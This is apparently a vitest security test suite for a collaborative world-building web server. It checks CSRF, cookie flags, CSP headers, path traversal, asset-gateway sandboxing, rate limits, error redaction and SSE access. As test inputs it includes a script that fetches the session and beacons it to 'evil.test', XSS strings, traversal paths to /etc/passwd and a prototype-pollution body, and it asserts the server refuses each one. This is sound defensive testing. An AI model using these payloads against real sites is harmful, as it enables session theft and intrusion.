/**
 * Security / limits, item 6: web hygiene against a real world server (API + agents + branching +
 * rooms + asset gateway) and the real production entry (scripts/serve.ts) over a temp `dist`.
 *
 * Already proven elsewhere (not repeated here):
 * - CORS allow-list, CSRF on POST /api/worlds incl. Bearer + disallowed Origin, JSON-only + 32 KB
 *   bodies, API security headers / CSP, log redaction, per-IP / per-user / guest-creation rate
 *   limits: security.test.ts (HTTP security / rate limits).
 * - HttpOnly + SameSite=Lax on http origins: auth.test.ts › guest sessions › creates a user + session,
 *   sets a hardened cookie and returns the token once; hosted config → Secure + __Host-:
 *   config.test.ts › config › accepts a complete hosted configuration.
 */
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { createId } from "@buildparty/protocol";
import type { Express } from "express";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { ConfigError, loadConfig } from "../src/config/config.js";
import { selection } from "./agents-helpers.js";
import { APP_ORIGIN, as, call, createTestDatabase, newGuest, startTestServer, worldWithRoles } from "./helpers.js";
import { assertNoInternals, dbSnapshot, type FullServer, startFullServer } from "./security-helpers.js";
import { box, proposal } from "./world-helpers.js";

const SNAP_EXCLUDE = ["sessions", "storage_operations"];
const settle = (ms = 150) => new Promise((r) => setTimeout(r, ms));
const EVIL = "http://evil.test";

/** Every route registered on the Express app: [METHOD, full path] (Express 5 / router 2 layers). */
function listRoutes(app: Express): Array<{ method: string; path: string }> {
  const out: Array<{ method: string; path: string }> = [];
  const walk = (stack: any[], prefix: string) => {
    for (const layer of stack) {
      const raw = typeof layer.rawPath === "string" ? layer.rawPath : "";
      if (layer.route) {
        for (const m of Object.keys(layer.route.methods)) if (layer.route.methods[m]) out.push({ method: m.toUpperCase(), path: prefix + layer.route.path });
      } else if (Array.isArray(layer.handle?.stack)) {
        walk(layer.handle.stack, prefix + (raw === "/" ? "" : raw));
      }
    }
  };
  walk((app as any).router.stack, "");
  return out;
}

describe("6.a CSRF: every state-changing route refuses cookie auth without / with a bad Origin and changes nothing", () => {
  let s: FullServer;
  beforeAll(async () => {
    s = await startFullServer({ agents: { autoStart: false } });
  }, 120_000);
  afterAll(async () => {
    await s?.stop();
  }, 120_000);

  it("enumerates the registered routes and probes each unsafe one three ways", async () => {
    const w = await worldWithRoles(s.baseUrl);
    const job = await as(s.baseUrl, w.owner).post(`/api/worlds/${w.worldId}/jobs`, { jobId: createId("job"), worldId: w.worldId, branchId: "main", baseRevision: 1, prompt: "plant a forest", selection: selection({ revision: 1, hit: [0, 0, 0] }) });
    expect(job.status).toBe(202);
    const inv = await as(s.baseUrl, w.owner).post(`/api/worlds/${w.worldId}/invites`, { role: "player", expiresInSec: 600, maxUses: 1 });
    const save = await as(s.baseUrl, w.owner).post(`/api/worlds/${w.worldId}/saves`, { label: "base" });
    expect(save.status).toBe(201);
    const ids: Record<string, string> = {
      worldId: w.worldId,
      branchId: "main",
      jobId: job.body.job.jobId,
      userId: w.builder.userId,
      inviteId: inv.body.invite.inviteId ?? inv.body.invite.id,
      saveId: save.body.save.saveId,
      revision: "1",
      index: "0",
    };
    const routes = listRoutes(s.world.app.app);
    const unsafe = routes.filter((r) => ["POST", "PUT", "PATCH", "DELETE"].includes(r.method));
    // Sanity: the enumeration really sees the whole API (auth, worlds, agents, branching, publish, alternatives).
    expect(unsafe.length).toBeGreaterThanOrEqual(35);
    for (const must of ["POST /api/worlds", "DELETE /api/worlds/:worldId", "PATCH /api/me/profile", "POST /api/worlds/:worldId/jobs", "POST /api/worlds/:worldId/jobs/:jobId/retry", "POST /api/worlds/:worldId/alternatives", "POST /api/worlds/:worldId/releases", "POST /api/session/logout", "POST /api/invites/redeem", "POST /api/worlds/:worldId/room-ticket"]) {
      expect(unsafe.map((r) => `${r.method} ${r.path}`)).toContain(must);
    }
    expect(routes.every((r) => r.path.startsWith("/api/"))).toBe(true);

    await settle(300);
    const before = await dbSnapshot(s.db, SNAP_EXCLUDE);
    const probes: Array<{ origin: string | null; headers?: Record<string, string>; code: string }> = [
      { origin: null, code: "csrfOriginRequired" },
      { origin: EVIL, code: "originNotAllowed" },
      { origin: "null", code: "originNotAllowed" }, // sandboxed iframe / data: page
      { origin: null, headers: { referer: `${EVIL}/attack.html` }, code: "originNotAllowed" },
    ];
    let probed = 0;
    for (const r of unsafe) {
      const p = r.path.replace(/:(\w+)/g, (_m, name: string) => ids[name] ?? `x${name}1`).replace(/\*\w+/g, "x");
      for (const probe of probes) {
        // The owner's cookie: the most privileged ambient credential, every route would accept it.
        const res = await call(s.baseUrl, r.method, p, r.method === "DELETE" ? undefined : {}, { cookie: w.owner.cookie, origin: probe.origin, ...(probe.headers ? { headers: probe.headers } : {}) });
        expect([r.method, r.path, res.status, res.body?.error?.code]).toEqual([r.method, r.path, 403, probe.code]);
        probed += 1;
      }
    }
    expect(probed).toBe(unsafe.length * probes.length);
    await settle(300);
    expect(await dbSnapshot(s.db, SNAP_EXCLUDE)).toEqual(before);
    // The session still works (logout / rotate / revoke-others were refused too).
    expect((await call(s.baseUrl, "GET", "/api/session", undefined, { cookie: w.owner.cookie })).status).toBe(200);
    // Colyseus' own HTTP matchmaker is not exposed (a second, unauthenticated way to reserve seats).
    const mm = await call(s.baseUrl, "POST", "/matchmake/joinOrCreate/world", {}, {});
    expect(mm.status).toBe(404);
  }, 120_000);
});

describe("6.b session cookie flags", () => {
  it("https APP_ORIGIN: __Host- cookie with Secure, HttpOnly, SameSite=Lax, Path=/ and no Domain; CSRF applies to it", async () => {
    const s = await startTestServer({ env: { APP_ORIGIN: "https://play.example" } });
    try {
      const r = await call(s.baseUrl, "POST", "/api/session/guest", { displayName: "Sec" });
      expect(r.status).toBe(201);
      const c = r.headers.get("set-cookie")!;
      expect(c).toMatch(/^__Host-bp_session=bps_/);
      for (const flag of [/;\s*Secure/i, /;\s*HttpOnly/i, /;\s*SameSite=Lax/i, /;\s*Path=\//i]) expect(c).toMatch(flag);
      expect(c).not.toMatch(/Domain=/i);
      const cookie = c.split(";")[0]!;
      const noOrigin = await call(s.baseUrl, "POST", "/api/worlds", { title: "x" }, { cookie, origin: null });
      expect([noOrigin.status, noOrigin.body.error.code]).toEqual([403, "csrfOriginRequired"]);
      expect((await call(s.baseUrl, "POST", "/api/worlds", { title: "x" }, { cookie, origin: "https://play.example" })).status).toBe(201);
      const out = await call(s.baseUrl, "POST", "/api/session/logout", {}, { cookie, origin: "https://play.example" });
      expect(out.status).toBe(204);
      const cleared = out.headers.get("set-cookie")!;
      expect(cleared).toMatch(/^__Host-bp_session=;/);
      for (const flag of [/;\s*Secure/i, /;\s*HttpOnly/i, /;\s*SameSite=Lax/i]) expect(cleared).toMatch(flag);
    } finally {
      await s.close();
    }
  });

  it("HOSTED=true: Secure + __Host- cookie; an http APP_ORIGIN is refused at startup", () => {
    const hosted = { HOSTED: "true", NODE_ENV: "production", APP_ORIGIN: "https://play.example", DATABASE_URL: "postgres://u:p@db.internal/bp", SESSION_SECRET: "k".repeat(48), STORAGE_PROVIDER: "local", AI_PROVIDER: "fixture", ASSET_PROVIDER: "procedural" };
    const { config } = loadConfig(hosted, { persistDevSecret: false });
    expect(config.session).toMatchObject({ cookieSecure: true, cookieName: "__Host-bp_session" });
    expect(() => loadConfig({ ...hosted, APP_ORIGIN: "http://play.example" }, { persistDevSecret: false })).toThrow(ConfigError);
  });
});

describe("6.c security headers on served web pages (scripts/serve.ts) and on the asset gateway", () => {
  let dir: string;
  let running: { port: number; close(): Promise<void> };
  let database: Awaited<ReturnType<typeof createTestDatabase>>;
  const SENTINEL = "TOP-SECRET-SENTINEL-6c";

  beforeAll(async () => {
    dir = mkdtempSync(path.join(os.tmpdir(), "bp-sec-web-"));
    const dist = path.join(dir, "dist");
    mkdirSync(path.join(dist, "assets"), { recursive: true });
    writeFileSync(path.join(dist, "index.html"), `<!doctype html><html><head><script type="module" src="/assets/app-abc123.js"></script></head><body><div id="root"></div></body></html>`);
    writeFileSync(path.join(dist, "assets", "app-abc123.js"), "console.log('app');\n");
    writeFileSync(path.join(dir, "secret.txt"), SENTINEL); // OUTSIDE dist: must never be served
    database = await createTestDatabase();
    const servePath = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../../../scripts/serve.ts");
    const mod: { serve: (env: NodeJS.ProcessEnv, o: { distDir: string; quiet: boolean }) => Promise<{ port: number; close(): Promise<void> }> } = await import(/* @vite-ignore */ servePath);
    running = await mod.serve(
      { NODE_ENV: "production", APP_ORIGIN: "https://play.example", SESSION_SECRET: "s".repeat(48), DATABASE_URL: database.url, PORT: "0", HOST: "127.0.0.1", DATA_DIR: path.join(dir, "data"), LOG_LEVEL: "error" },
      { distDir: dist, quiet: true },
    );
  }, 120_000);
  afterAll(async () => {
    await running?.close().catch(() => undefined);
    await database?.drop().catch(() => undefined);
    rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
  }, 120_000);

  const get = (p: string, method = "GET") => fetch(`http://127.0.0.1:${running.port}${p}`, { method, redirect: "manual" });

  it("index, SPA routes and hashed assets carry CSP (no inline script), nosniff, HSTS, frame-ancestors none and exact types", async () => {
    for (const p of ["/", "/w/some-world", "/assets/app-abc123.js"]) {
      const r = await get(p);
      expect([p, r.status]).toEqual([p, 200]);
      const csp = r.headers.get("content-security-policy")!;
      const script = /script-src ([^;]*)/.exec(csp)![1]!;
      expect(script).toContain("'self'");
      expect(script).not.toMatch(/'unsafe-inline'|'unsafe-eval'|\*/);
      for (const d of ["default-src 'self'", "object-src 'none'", "frame-ancestors 'none'", "base-uri 'self'", "form-action 'self'", "upgrade-insecure-requests"]) expect(csp).toContain(d);
      expect(r.headers.get("x-content-type-options")).toBe("nosniff");
      expect(r.headers.get("strict-transport-security")).toMatch(/max-age=31536000/);
      expect(r.headers.get("referrer-policy")).toBe("no-referrer");
      expect(r.headers.get("x-powered-by")).toBeNull();
      expect(r.headers.get("content-type")).toBe(p.endsWith(".js") ? "text/javascript; charset=utf-8" : "text/html; charset=utf-8");
      expect(r.headers.get("cache-control")).toBe(p.endsWith(".js") ? "public, max-age=31536000, immutable" : "no-cache");
    }
  });

  it("path traversal, missing files and non-GET methods never serve files outside dist or leak internals", async () => {
    for (const p of ["/..%2fsecret.txt", "/%2e%2e/secret.txt", "/assets/..%2f..%2fsecret.txt", "/..%5csecret.txt", "/missing.js"]) {
      const r = await get(p);
      const text = await r.text();
      expect([p, r.status]).toEqual([p, 404]);
      expect(text).not.toContain(SENTINEL);
      assertNoInternals(text);
      expect(r.headers.get("x-content-type-options")).toBe("nosniff");
    }
    const post = await get("/", "POST");
    expect(post.status).toBe(404);
    assertNoInternals(await post.text());
    // The API still answers on the same origin.
    expect((await get("/api/health")).status).toBe(200);
  });
});

describe("6.c asset gateway: user content cannot execute on the app origin", () => {
  let s: FullServer;
  beforeAll(async () => {
    s = await startFullServer({ agents: { autoStart: false } });
  }, 120_000);
  afterAll(async () => {
    await s?.stop();
  }, 120_000);

  it("HTML disguised as a model is refused at storage; user text is served as JSON with nosniff + sandbox CSP; others get 404", async () => {
    const w = await worldWithRoles(s.baseUrl);
    const html = new TextEncoder().encode(`<html><body><script>fetch('/api/session').then(r=>r.text()).then(t=>navigator.sendBeacon('${EVIL}',t))</script></body></html>`);
    const { contentHash } = await import("@buildparty/archil");
    const modelHash = contentHash(html);
    const XSS = "<script>alert(document.cookie)</script><img src=x onerror=alert(1)>";
    const host = await s.world.services.registry.acquire(w.worldId, "main");
    let snap: { hash: string; kind: string } | undefined;
    try {
      await host.service.drain();
      const rev = host.service.head.revision;
      const actor = { userId: w.owner.userId, role: "owner", via: "manual" };
      // 1) an HTML payload labelled text/html, or disguised as a model, never reaches storage or the manifest.
      for (const mime of ["text/html", undefined]) {
        const ent = { ...box("evil-model", [6, 10, 6]), assets: { model: modelHash } };
        const [c] = await host.commit([{ ...proposal(w.worldId, host.service.head.revision, [{ op: "add", entity: ent }]), actor } as never], [{ kind: "model", bytes: html, ...(mime ? { mime } : {}) }]);
        expect(c!.status).not.toBe("committed");
      }
      expect(host.service.head.revision).toBe(rev);
      expect(host.service.headAssets().some((a) => a.hash === modelHash)).toBe(false);
      // 2) script-looking user text inside world data (an entity name) is committed normally.
      const [ok] = await host.commit([{ ...proposal(w.worldId, rev, [{ op: "add", entity: { ...box("xss-name", [6, 10, 6]), name: XSS } }]), actor } as never]);
      expect(ok!.status).toBe("committed");
      await host.service.drain();
      snap = host.service.headBlobs().find((b) => b.kind === "snapshot");
    } finally {
      await s.world.services.registry.release(host);
    }
    const url = (kind: string, hash: string) => `/api/assets/${w.worldId}/main/${kind}/${hash}`;
    expect((await as(s.baseUrl, w.owner).get(url("model", modelHash))).status).toBe(404);

    // Find the snapshot chunk that holds the script-looking name and fetch it as a member.
    let doc: Awaited<ReturnType<ReturnType<typeof as>["get"]>> | null = null;
    const h2 = await s.world.services.registry.acquire(w.worldId, "main");
    const snaps = h2.service.headBlobs().filter((b) => b.kind === "snapshot");
    await s.world.services.registry.release(h2);
    for (const b of snaps) {
      const r = await as(s.baseUrl, w.player).get(url("snapshot", b.hash));
      expect(r.status).toBe(200);
      if (JSON.stringify(r.body).includes("<script>alert")) doc = r;
      expect(r.headers.get("content-type")).toMatch(/^application\/json/);
      expect(r.headers.get("content-security-policy")).toBe("default-src 'none'; sandbox");
      expect(r.headers.get("x-content-type-options")).toBe("nosniff");
      expect(r.headers.get("cache-control")).toBe("private, max-age=31536000, immutable");
    }
    expect(doc).not.toBeNull();
    snap = snaps[0];
    // Access: strangers, signed-out callers, wrong kinds and malformed hashes all look identical (404).
    const real = snap!.hash;
    for (const [g, u] of [
      [w.stranger, url("snapshot", real)],
      [null, url("snapshot", real)],
      [w.player, url("texture", real)],
      [w.player, url("model", "sha256:../../etc/passwd")],
      [w.player, `/api/assets/${w.worldId}/..%2f..%2fmain/snapshot/${real.slice(7)}`],
    ] as const) {
      const r = await as(s.baseUrl, g).get(u);
      expect([u, r.status]).toEqual([u, 404]);
      assertNoInternals(r.body);
    }
    // No unsafe method exists on the gateway.
    const del = await call(s.baseUrl, "DELETE", url("model", modelHash), undefined, { token: w.owner.token });
    expect(del.status).toBe(404);
  });
});

describe("6.d rate limits on auth, invite, room-ticket and gallery routes (state unchanged when limited)", () => {
  it("recovery redemption, invite inspection/redemption and anonymous gallery reads are limited per IP", async () => {
    const tight = { capacity: 2, refillPerSec: 0.001 };
    const s = await startFullServer({ agents: { autoStart: false }, rateLimits: { recoveryRedeem: tight, inviteRedeem: tight, publicRead: tight } });
    try {
      const owner = await newGuest(s.baseUrl, "Owner");
      const w = await as(s.baseUrl, owner).post("/api/worlds", { title: "Limited" });
      const link = await as(s.baseUrl, owner).post("/api/me/recovery-links", {});
      expect(link.status).toBe(201);
      const inv = await as(s.baseUrl, owner).post(`/api/worlds/${w.body.worldId}/invites`, { role: "builder", expiresInSec: 600, maxUses: 5 });
      const joiner = await newGuest(s.baseUrl, "Joiner");
      await settle();

      // Recovery: two bad guesses use the bucket; the REAL link is then refused and stays unused.
      for (let i = 0; i < 2; i++) expect((await call(s.baseUrl, "POST", "/api/session/recover", { token: `bpr_${"A".repeat(43)}` })).status).toBe(404);
      let before = await dbSnapshot(s.db, SNAP_EXCLUDE);
      const rec = await call(s.baseUrl, "POST", "/api/session/recover", { token: link.body.token });
      expect([rec.status, rec.body.error.code]).toEqual([429, "rateLimited"]);
      expect(rec.headers.get("retry-after")).toMatch(/^\d+$/);
      expect(rec.headers.get("set-cookie")).toBeNull();
      await settle();
      expect(await dbSnapshot(s.db, SNAP_EXCLUDE)).toEqual(before);

      // Invites: inspect + redeem share the bucket; the valid redeem is refused and grants nothing.
      for (let i = 0; i < 2; i++) expect((await as(s.baseUrl, joiner).post("/api/invites/inspect", { token: `bpi_${"B".repeat(43)}` })).status).toBe(404);
      before = await dbSnapshot(s.db, SNAP_EXCLUDE);
      const red = await as(s.baseUrl, joiner).post("/api/invites/redeem", { token: inv.body.token });
      expect([red.status, red.body.error.code]).toEqual([429, "rateLimited"]);
      await settle();
      expect(await dbSnapshot(s.db, SNAP_EXCLUDE)).toEqual(before);

      // Gallery: anonymous reads limited per IP; a signed-in reader is not (own per-user bucket).
      const anon = [];
      for (let i = 0; i < 3; i++) anon.push((await call(s.baseUrl, "GET", "/api/gallery")).status);
      expect(anon).toEqual([200, 200, 429]);
      expect((await call(s.baseUrl, "GET", `/api/releases/${"rel_" + "x".repeat(10)}/thumbnail`)).status).toBe(429);
      expect((await as(s.baseUrl, owner).get("/api/gallery")).status).toBe(200);
    } finally {
      await s.stop();
    }
  }, 120_000);

  it("room tickets are limited per user (429 with Retry-After, no seat reserved, nothing written)", async () => {
    const s = await startFullServer({ agents: { autoStart: false }, rateLimits: { perUser: { capacity: 5, refillPerSec: 0.001 } } });
    try {
      const owner = await newGuest(s.baseUrl, "Ticketer");
      const w = await as(s.baseUrl, owner).post("/api/worlds", { title: "Tickets" }); // 1 token
      const statuses: number[] = [];
      for (let i = 0; i < 4; i++) statuses.push((await as(s.baseUrl, owner).post(`/api/worlds/${w.body.worldId}/room-ticket`, {})).status);
      expect(statuses).toEqual([200, 200, 200, 200]);
      await settle(300);
      const before = await dbSnapshot(s.db, SNAP_EXCLUDE);
      const r = await as(s.baseUrl, owner).post(`/api/worlds/${w.body.worldId}/room-ticket`, {});
      expect([r.status, r.body.error.code]).toEqual([429, "rateLimited"]);
      expect(r.headers.get("retry-after")).toMatch(/^\d+$/);
      expect(r.body.ticket).toBeUndefined();
      await settle(300);
      expect(await dbSnapshot(s.db, SNAP_EXCLUDE)).toEqual(before);
      // Another user is unaffected.
      const other = await newGuest(s.baseUrl, "Other");
      expect((await as(s.baseUrl, other).get("/api/session")).status).toBe(200);
    } finally {
      await s.stop();
    }
  }, 120_000);
});

describe("6.e error bodies never carry stack traces, file paths, SQL or driver errors", () => {
  let s: FullServer;
  const extend = (app: Express) => {
    app.get("/api/__test/throw", () => {
      const e = new Error("ENOENT: no such file or directory, open 'C:\\srv\\bp\\apps\\server\\src\\secret.ts'");
      e.stack = `${e.message}\n    at Object.handler (C:\\srv\\bp\\apps\\server\\src\\routes.ts:12:3)`;
      throw e;
    });
    app.get("/api/__test/reject", async () => {
      throw new Error("connect ECONNREFUSED 10.0.0.5:5432 (SELECT * FROM users)");
    });
  };
  beforeAll(async () => {
    s = await startFullServer({ agents: { autoStart: false }, extend });
  }, 120_000);
  afterAll(async () => {
    await s?.stop();
  }, 120_000);

  it("a throwing route (sync and async) returns the generic 500 body; the detail stays in the server log", async () => {
    for (const p of ["/api/__test/throw", "/api/__test/reject"]) {
      const r = await call(s.baseUrl, "GET", p);
      expect(r.status).toBe(500);
      expect(r.body).toEqual({ error: { code: "internal", message: "Something went wrong on our side." } });
      expect(r.headers.get("content-type")).toMatch(/^application\/json/);
      assertNoInternals(r.body);
    }
    expect(s.logs.some((l) => l.includes("unhandled error"))).toBe(true);
  });

  it("a database failure mid-request returns the generic 500 body", async () => {
    const g = await newGuest(s.baseUrl, "DbDown");
    const original = s.db.query;
    s.db.query = (async () => {
      throw Object.assign(new Error('relation "sessions" does not exist at character 15: SELECT * FROM sessions'), { code: "42P01", routine: "parserOpenTable", file: "parse_relation.c" });
    }) as typeof s.db.query;
    try {
      const r = await as(s.baseUrl, g).get("/api/worlds");
      expect(r.status).toBe(500);
      expect(r.body).toEqual({ error: { code: "internal", message: "Something went wrong on our side." } });
      assertNoInternals(r.body);
      const health = await call(s.baseUrl, "GET", "/api/health");
      expect([health.status, health.body.db]).toEqual([503, "down"]);
      assertNoInternals(health.body);
    } finally {
      s.db.query = original;
    }
  });

  it("malformed inputs (bad URI encoding, out-of-range cursor, oversized fields, unknown routes) never leak internals", async () => {
    const g = await newGuest(s.baseUrl, "Fuzzer");
    const cursor = Buffer.from("-271821-04-20T00:00:00.000Z|rel_x").toString("base64url");
    const cases: Array<[string, string, unknown]> = [
      ["GET", "/api/worlds/%E0%A4%A", undefined],
      ["GET", `/api/gallery?cursor=${cursor}`, undefined],
      ["GET", "/api/gallery?limit=1e309", undefined],
      ["POST", "/api/worlds", { title: "t".repeat(5000) }],
      ["POST", "/api/worlds", { title: "x", __proto__: { admin: true }, constructor: { prototype: { admin: true } } }],
      ["GET", "/api/worlds/../../etc/passwd", undefined],
      ["GET", "/nope/%E0%A4%A", undefined],
    ];
    for (const [m, p, b] of cases) {
      const r = await call(s.baseUrl, m, p, b, { token: g.token });
      expect([m, p, r.status >= 400 && r.status < 600]).toEqual([m, p, true]);
      assertNoInternals(r.body);
    }
    // The server is still healthy afterwards.
    expect((await call(s.baseUrl, "GET", "/api/health")).status).toBe(200);
  });
});

describe("6.f SSE endpoints are authenticated and membership-checked", () => {
  let s: FullServer;
  beforeAll(async () => {
    s = await startFullServer({ agents: { autoStart: false } });
  }, 120_000);
  afterAll(async () => {
    await s?.stop();
  }, 120_000);

  const sse = async (p: string, o: { token?: string; cookie?: string; method?: string; body?: unknown } = {}) => {
    const ctl = new AbortController();
    const headers: Record<string, string> = { accept: "text/event-stream" };
    if (o.token) headers.authorization = `Bearer ${o.token}`;
    if (o.cookie) {
      headers.cookie = o.cookie;
      headers.origin = APP_ORIGIN;
    }
    if (o.body !== undefined) headers["content-type"] = "application/json";
    const res = await fetch(s.baseUrl + p, { method: o.method ?? "GET", headers, signal: ctl.signal, ...(o.body !== undefined ? { body: JSON.stringify(o.body) } : {}) });
    const type = res.headers.get("content-type") ?? "";
    let first = "";
    if (type.startsWith("text/event-stream")) {
      const reader = res.body!.getReader();
      const chunk = await reader.read();
      first = new TextDecoder().decode(chunk.value ?? new Uint8Array());
      ctl.abort();
    } else first = await res.text();
    return { status: res.status, type, first };
  };

  it("job progress stream: 401 signed out (also with a token in the query), 404 for strangers and for members who did not create the job, 200 for the creator", async () => {
    const w = await worldWithRoles(s.baseUrl);
    const j = await as(s.baseUrl, w.owner).post(`/api/worlds/${w.worldId}/jobs`, { jobId: createId("job"), worldId: w.worldId, branchId: "main", baseRevision: 1, prompt: "plant a forest", selection: selection({ revision: 1, hit: [0, 0, 0] }) });
    expect(j.status).toBe(202);
    const p = `/api/worlds/${w.worldId}/jobs/${j.body.job.jobId}/events`;
    const anon = await sse(p);
    expect([anon.status, anon.type]).toEqual([401, expect.stringMatching(/^application\/json/)]);
    expect((await sse(`${p}?token=${w.owner.token}&access_token=${w.owner.token}`)).status).toBe(401);
    expect((await sse(p, { token: w.stranger.token })).status).toBe(404);
    for (const g of [w.builder, w.player, w.spectator]) {
      const r = await sse(p, { token: g.token });
      expect([r.status, r.type.startsWith("text/event-stream")]).toEqual([404, false]);
      expect(r.first).not.toContain("plant a forest");
    }
    const mine = await sse(p, { cookie: w.owner.cookie });
    expect([mine.status, mine.type]).toEqual([200, "text/event-stream"]);
    // A revoked session loses access.
    const rot = await as(s.baseUrl, w.owner).post("/api/session/rotate", {});
    expect(rot.status).toBe(200);
    expect((await sse(p, { token: w.owner.token })).status).toBe(401);
  });

  it("world-creation stream: signed out is 401 JSON and creates nothing", async () => {
    await settle();
    const before = await dbSnapshot(s.db, SNAP_EXCLUDE);
    const r = await sse("/api/worlds", { method: "POST", body: { title: "Streamed", prompt: "a castle on a hill" } });
    expect([r.status, r.type]).toEqual([401, expect.stringMatching(/^application\/json/)]);
    await settle();
    expect(await dbSnapshot(s.db, SNAP_EXCLUDE)).toEqual(before);
  });
});
